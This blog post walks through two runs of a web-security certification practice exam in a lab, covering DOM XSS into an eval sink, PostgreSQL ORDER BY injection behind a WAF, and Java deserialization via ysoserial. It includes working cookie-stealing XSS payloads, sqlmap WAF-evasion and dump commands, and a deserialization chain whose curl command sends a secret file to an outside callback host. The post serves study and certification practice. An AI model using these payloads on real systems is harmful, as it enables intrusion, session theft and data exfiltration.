---
layout: post
title: "Twice Through the Same Chain: Where the Copy-Paste Broke"
date: 2026-12-04
categories: [web-security, walkthrough]
tags: [portswigger, bscp, practice-exam, burp-suite, dom-xss, sql-injection, deserialization, ysoserial, waf-bypass, identification]
excerpt: "I ran PortSwigger's BSCP practice exam twice, and both times it was the same three bugs in the same order — a DOM XSS into an eval sink, a PostgreSQL ORDER BY injection, a Java deserialization on a cookie. Then the second run blocked every shortcut from the first: the XSS filter killed parentheses so I couldn't call a function, the SQLi sat behind a WAF, and the byte-identical deserialization cookie refused my gadget. Identification was free. Exploitation mutated every single time."
description: "Two BSCP practice-exam runs, the same three-stage chain both times, and a second run that broke every copy-paste from the first — parens-blocked XSS, a WAF on the SQLi, and a deserialization gadget that changed library versions."
lang: en
page_id: twice-through-the-same-chain
permalink: /posts/twice-through-the-same-chain/
---

I had the administrator password in hand, I was logged in, and I'd just found the same `admin-prefs` cookie I'd cracked sixty minutes earlier — byte for byte the same serialized object. So I pasted in the exact ysoserial payload that had read `/home/carlos/secret` on the first app, sent it, and got a `500` and nothing else. No Collaborator hit. Same cookie, same gadget, same command, same me, one hour later. The first run of the practice exam taught me the chain. The second run spent two hours teaching me that knowing the chain and knowing the *exploit* are different things — and the gap between them is exactly where the exam lives.

## Setup

PortSwigger's BSCP practice exam is two web apps and a four-hour clock, the same three-stage shape as the real thing: **Stage 1 foothold**, **Stage 2 privilege escalation**, **Stage 3 data exfiltration**. I ran it twice. Both runs, the apps turned out to be the same three vulnerability classes in the same order:

1. a **DOM XSS** landing in an `eval` sink, for the foothold;
2. a **PostgreSQL `ORDER BY` SQL injection**, for privesc;
3. a **Java deserialization** on a cookie, for exfil.

And both times I finished with an hour to spare. That sounds like comfort until you notice the hour is precisely what the twists would have eaten if I'd kept treating run two as run one. The identification repeated and cost me almost nothing. The exploitation changed at every stage, and each change was a small lesson in why "same vuln" is not "same attack."

## Scoreboard

| Stage | Vuln class | Run 1 — how it exploited | Run 2 — the twist that broke the copy-paste |
|---|---|---|---|
| 1 | DOM XSS → `eval` sink | Filter blocked only the *exfil* keywords; a `window['alert'](...)` call sailed through, so I hid the stealer in `eval(atob(…))` | Filter blocked **parentheses** — no function calls at all; execution had to go through an **assignment** (`location=…`), which forced a different breakout |
| 2 | PostgreSQL `ORDER BY` SQLi | sqlmap confirmed on the first try, error-based dump | A **WAF** answered every probe with `403`; needed `--random-agent` + `--tamper` to get through |
| 3 | Java deserialization (cookie) | `ysoserial CommonsCollections6` → RCE → exfil | **Byte-identical cookie**, but CC6 didn't fire; the gadget had moved to **Commons Collections 4.0**, found with a URLDNS probe |

Three stages, three disguises for the same truth: the tell that names the bug was reusable; the payload never was.

## Stage 1 — The XSS that wouldn't let me call a function

Both apps had the identical sink. A search box fetches results over XHR and does this with the response:

```javascript
eval('var searchResultsObj = ' + this.responseText);
```

The server reflects your search term, unescaped, into the JSON that gets `eval`'d:

```json
{"results":[],"searchTerm":"YOUR_INPUT_HERE"}
```

So this isn't HTML XSS — an `<img onerror>` lands inside a JS string and just sits there. It's **JavaScript injection**: you break out of the string and your input *is* code. **Stage 1, interactive** — the payload has to fire in the victim's browser, delivered from the exploit server.

**Run 1** had a server-side deny-list — "Potentially dangerous search term" — but a loose one. A bracket-notation call went straight through:

```
"-window['alert'](window['document']['cookie'])-"
```

It only blocked the *exfiltration*: `fetch`, `Image`, the literal `document.cookie`. The fix was to stop handing the filter any readable keywords and bury the whole stealer in base64:

```
"-window['eval'](window['atob']('<base64 of: new Image().src=...+document.cookie>'))-"
```

Nothing but `window`, `eval`, `atob` in clear text; the filter sees opaque base64; the cookie lands on Collaborator. Carlos's session, stolen.

**Run 2** looked like a copy-paste job and wasn't. First, the filter was stricter — the *same* bracket `alert` call that worked an hour ago was now rejected outright. The base64 `eval(atob(…))` trick was rejected too. I isolated it with single-token probes (`"-window-"`, `"-eval-"`, `"-atob-"` all passed; `"-alert(1)-"` didn't) and the answer was blunt: **parentheses were blocked.** No `(`, no `)`. You can't call a function without them — which kills `alert`, `fetch`, `Image`, `atob`, `String.fromCharCode`, everything.

What's left when you can't call anything? **Assignment.** You don't call a function, you set a property for its side effect:

```javascript
location='//COLLAB/'+document.cookie
```

No parentheses anywhere. `location=` triggers a navigation; the cookie rides along in the URL; you read it off the exploit-server access log or Collaborator. But the first version of this threw a syntax error in the console, and the error is the whole lesson:

```
Uncaught SyntaxError: Invalid left-hand side in assignment
```

I'd reused Run 1's breakout shape, `"-…-"`, which wraps the payload as an operand:

```javascript
{"searchTerm":""-location='//COLLAB/'+document.cookie-""}
```

Here `""-location` parses as a *subtraction*, and then `=` tries to assign to `("" - location)` — not a valid left-hand side. The `"-…-"` wrapper works for an **expression or a call** (`"" - alert(…) - ""` is a fine subtraction of a return value), but an **assignment** can't be an operand. The fix is to stop wrapping and make the assignment a statement of its own:

```
"};location='//COLLAB/'+document.cookie;//
```

Which closes cleanly:

```javascript
var searchResultsObj = {"results":[],"searchTerm":""};location='//COLLAB/'+document.cookie;//"}
```

`"}` ends the string and the object; `;` starts a new statement; `//` comments out the trailing `"}` the server appended. That's the breakout rule I didn't have a name for until this run:

| What you inject | Breakout shape |
|---|---|
| An expression or **call** (`alert(…)`, `fetch(…)`) | `"-…-"` — your code is an operand |
| An **assignment** or multiple statements (`location=…`) | `"};…;//` — close, run a statement, comment the rest |

HTTP and JS failing on different layers, again: the *filter* (HTTP/server) decided I couldn't use parentheses, and the *parser* (JS/client) decided my assignment couldn't be an operand. Two independent walls, each needing its own answer.

## Stage 2 — The same injection, now behind a WAF

Both apps had a PostgreSQL injection in the sort parameter of an advanced search — an `ORDER BY` context, which matters: you can't `UNION` inside `ORDER BY`, so this is boolean/error/time-based territory, not the tidy union dump. Burp's passive scan flagged it both times by appending a quote (`order=ASC'`).

**Run 1** was the clean version. Point sqlmap at the parameter, let it work:

```bash
sqlmap -u 'https://LAB-ID.web-security-academy.net/advanced_search?...&organize_by=DATE&...' \
  -p organize_by --batch --dbms=postgresql --level=5 --risk=3 --technique=BEST \
  --cookie='session=...; _lab=...'
```

It confirmed boolean-, error-, and stacked-query injection on the first pass. Error-based is the one you want for dumping — fast, no five-second time delays per character:

```bash
sqlmap ... -p organize_by --technique=E -D public -T users -C username,password --dump
```

Credentials in clear text (these labs don't hash), log in as `administrator`, done.

**Run 2** ran the same command and got `[CRITICAL] all tested parameters do not appear to be injectable` — alongside **`403 (Forbidden) - 1239 times`**. A WAF. The injection was real (Burp's quote still broke it); the WAF was just dropping sqlmap's payloads on sight, starting with its User-Agent. Two switches got through:

```bash
sqlmap -u 'https://LAB-ID.web-security-academy.net/filtered_search?...&order=ASC&...' \
  -p order --batch --dbms=postgresql --level=5 --risk=3 \
  --random-agent --tamper=space2comment,between,charencode \
  --cookie='session=...; _lab=...'
```

`--random-agent` drops the "I am sqlmap" header; the tamper scripts rewrite the payloads so the signature doesn't match — `space2comment` kills the spaces the WAF keys on, `between` rewrites comparison operators, `charencode` URL-encodes the rest. It confirmed immediately, PostgreSQL, error-based available again. Keep the same evasion flags on the dump or you walk straight back into the `403` wall.

The `500`s that error-based throws look alarming in the run log and are completely normal here: the `CASE`/`CAST` technique *extracts data through controlled SQL errors*. The status code is the exfil channel, not a failure.

## Stage 3 — The identical cookie that refused my gadget

Both apps carried a cookie named `admin-prefs`, and the first look is the whole identification:

```
admin-prefs=H4sIAAAAAAAA%2f...
```

`%2f` means URL-encoded; strip that and it starts `H4sI`, which is the base64 of the gzip magic bytes (`1f 8b 08`). So the pipeline is URL-decode → base64 → gunzip, and what falls out begins `ac ed 00 05`:

```
¬í sr lab.actions.common.serializable.AdminPrefs ...
```

`0xACED` is Java's serialization stream magic. The server is calling `readObject()` on a value I control — **insecure Java deserialization**, **Stage 3, non-interactive** (I trigger it with my own request, no victim needed). The reflex that finds this is simple and worth drilling: *any cookie that is base64 and/or gzip of something gets decoded, every time.* The magic bytes name the language on sight:

| First bytes / prefix | Runtime |
|---|---|
| `AC ED 00 05` · base64 `rO0AB` · gzip+b64 `H4sI…` | **Java** |
| `O:8:"…"` · base64 of `a:2:{…}` | **PHP** |
| `80 04` / `80 05` · base64 `gAS…` | **Python pickle** |
| `AAEAAAD/////` | **.NET** |

In Run 2 the cookie was *byte-for-byte* the same `AdminPrefs` object as Run 1. I assumed the exploit was identical too. It wasn't.

**Run 1** was a straight ysoserial job, once I'd fought past the fact that ysoserial was built for Java 8 and my box runs JDK 25 (the module system blocks the reflection it needs; `CommonsCollections6` sidesteps the `TemplatesImpl`/xalan gadget and wants only a handful of `--add-opens`):

```bash
INNER='curl -s -d @/home/carlos/secret https://COLLAB/exfil'
B64=$(printf %s "$INNER" | base64 -w0)
java --add-opens=java.base/java.lang=ALL-UNNAMED \
     --add-opens=java.base/java.util=ALL-UNNAMED \
     --add-opens=java.base/java.lang.reflect=ALL-UNNAMED \
  -jar ysoserial.jar CommonsCollections6 "bash -c {echo,$B64}|{base64,-d}|bash" \
  | gzip | base64 -w0 | python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.stdin.read()))'
```

`Runtime.exec` isn't a shell — no pipes, no redirects, spaces split arguments — so the command is smuggled in with the brace trick: `bash -c {echo,BASE64}|{base64,-d}|bash` has no spaces inside the token `bash -c` receives, and `bash` expands the braces back into a real pipeline. Drop the output into `admin-prefs`, send it to `/admin`, poll Collaborator, the secret is in the POST body.

**Run 2**: same command, same CC6, `500`, silence. And here's where I nearly burned the spare hour — a `500` *feels* like execution (deserialization threw after running the gadget, like Run 1). It isn't proof of anything. The gadget can be absent from the classpath and the deserialization throws without ever running my command. I needed to separate "deserialization works" from "this gadget fires," and the probe for that is **URLDNS**:

```bash
java --add-opens=java.base/java.net=ALL-UNNAMED \
  -jar ysoserial.jar URLDNS http://COLLAB \
  | gzip | base64 -w0 | python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.stdin.read()))'
```

URLDNS uses only JDK classes — no external library — and does a single DNS lookup when deserialized. The lookup landed on Collaborator. That answered two questions at once: deserialization reaches the sink, and the box can reach out. So the problem was purely the **RCE gadget**, and the reason is library versions:

| ysoserial gadget | Needs Apache Commons Collections |
|---|---|
| `CommonsCollections5` · `6` · `7` | **3.1** |
| `CommonsCollections2` · `4` | **4.0** |

Run 1 had Commons Collections 3.1 (CC6 fired). Run 2, apparently, didn't. Rather than guess, I generated one payload per candidate gadget, each running `nslookup <label>.COLLAB` with a label naming the gadget (`cc2`, `cc3`, `cc4`, `beanutils1`, …), fired all of them, and watched which label came back in DNS. `cc4` arrived: **CommonsCollections4**, Commons Collections 4.0. Swap the gadget, keep the brace-trick command, read the secret.

The `500` meant nothing. The DNS label meant everything. Status codes lie on this bug; the out-of-band hit is the only truth.

## The pattern

Three stages, and at every one the same split: **identification was cheap and repeated; exploitation was specific and mutated.** The `eval` sink announced itself the same way both times. The `ORDER BY` quote broke the same way both times. The `H4sI…` → `0xACED` cookie decoded to the same class both times. If the exam graded identification, run two would've been fifteen minutes.

But it grades exploitation, and the second app changed exactly the thing I'd stopped looking at. The XSS filter went from "blocks exfil words" to "blocks parentheses," and that one difference moved me from *calling* a function to *assigning* a property — a different breakout, a different everything. The SQLi grew a WAF, and the injection I'd already proven was worthless until `--tamper` reshaped the payload. The deserialization cookie was literally the same bytes, and the gadget still changed library versions underneath it.

The honest through-line is that **my first move in run two was wrong at every stage, and always for the same reason**: I reached for run one's payload instead of re-reading what *this* app was actually rejecting. The filter error, the `403` count, the silent `500` — each was telling me precisely what had changed, and each time the fix started the moment I read the signal instead of resending the shortcut.

## Exam and field

**The identification tell and the exploit are two different skills — budget them separately.** Recognizing a Java-serialized cookie (`H4sI…`/`rO0…`/`AC ED`) is a thirty-second reflex. Landing RCE through it is a gadget hunt that depends on the server's exact libraries. Don't let a fast identification trick you into expecting a fast exploit.

**When a payload stops working across two apps of the same class, isolate what changed with single-token probes.** The parens-blocked filter fell out of `"-window-"` (pass) versus `"-alert(1)-"` (fail) in four requests. Guessing would've cost far more.

**Know your breakout contexts.** An injection into a JS string that gets `eval`'d breaks out differently for a call (`"-expr-"`) than for an assignment or multiple statements (`"};stmt;//"`). `Invalid left-hand side in assignment` is the parser telling you your statement was wrapped as an operand — change the breakout, not the payload.

**A WAF turns a confirmed injection into `403`s, not into "not injectable."** When sqlmap says a parameter isn't injectable *and* the log is full of `403`s, that's evasion work, not a dead bug: `--random-agent` first, then `--tamper` scripts matched to what the WAF keys on.

**On blind deserialization, the status code is noise — use URLDNS to split the diagnosis.** A `500` proves nothing. URLDNS (pure-JDK, no library) answers "does deserialization reach the sink and can the box egress?" in one shot; only then do you cycle RCE gadgets, and label each one so the out-of-band hit names the winner.

**Commons Collections comes in two library versions and ysoserial splits on them.** CC5/6/7 need 3.1; CC2/4 need 4.0. Two apps of the same exam family can ship different versions, so a gadget that worked an hour ago is not a given.

## What comes next

The practice exam gave me the chain twice, and the lesson isn't the chain — it's that the exam's variety lives one level under the vuln class, in the exact filter, the exact WAF rule, the exact library version. So the next sessions stop drilling *identification* (that reflex is there) and start drilling *the pivot*: the moment a known payload bounces, how fast do I read the specific signal — the filter message, the `403` count, the silent `500` — and reshape the exploit instead of resending it? I want "the copy-paste just failed" to trigger a single-token isolation sweep automatically, the way decoding a weird cookie already does. When the pivot is a reflex and not a two-minute stall, I book the real exam.

## Takeaways

- Identification and exploitation are separate budgets: an `eval` sink, an `ORDER BY` quote, and an `H4sI…`/`0xACED` cookie each name themselves instantly, but the payload that beats each one is specific to that app's filter, WAF, and libraries.
- Breakout context decides the shape: inject a **call** into an `eval`'d string with `"-expr-"`, but an **assignment** (`location=…`, the only execution left when parentheses are filtered) with `"};stmt;//"` — `Invalid left-hand side in assignment` means you wrapped a statement as an operand.
- A confirmed SQLi answering with `403 × N` is a WAF, not a non-bug: `--random-agent` to drop sqlmap's User-Agent, then `--tamper=space2comment,between,charencode` to reshape the payload past the signature.
- On blind Java deserialization a `500` proves nothing — fire **URLDNS** (pure JDK) to confirm the sink is reached and the box can egress, *then* cycle RCE gadgets, labelling each (`nslookup cc2.COLLAB`, `cc4.…`) so the DNS hit names the one that fires.
- ysoserial's Commons Collections gadgets split by library version — CC5/6/7 want 3.1, CC2/4 want 4.0 — so a byte-identical cookie can still need a different gadget on a different app.

## Useful references

- [PortSwigger Web Security Academy: DOM-based vulnerabilities](https://portswigger.net/web-security/dom-based) · [SQL injection](https://portswigger.net/web-security/sql-injection) · [Insecure deserialization](https://portswigger.net/web-security/deserialization) · [Exploiting Java deserialization with ysoserial](https://portswigger.net/web-security/deserialization/exploiting)
- [frohoff/ysoserial](https://github.com/frohoff/ysoserial) · [sqlmap tamper scripts](https://github.com/sqlmapproject/sqlmap/tree/master/tamper)
- [botesjuan — Burp Suite Certified Practitioner Exam Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study) · [My BSCP exam notes](https://github.com/matteo-brandolino/bscp-exam-notes)

*All techniques shown were performed on an isolated lab environment (PortSwigger's Web Security Academy). Running these attacks against systems you don't own or have written authorization to test is illegal in most jurisdictions.*
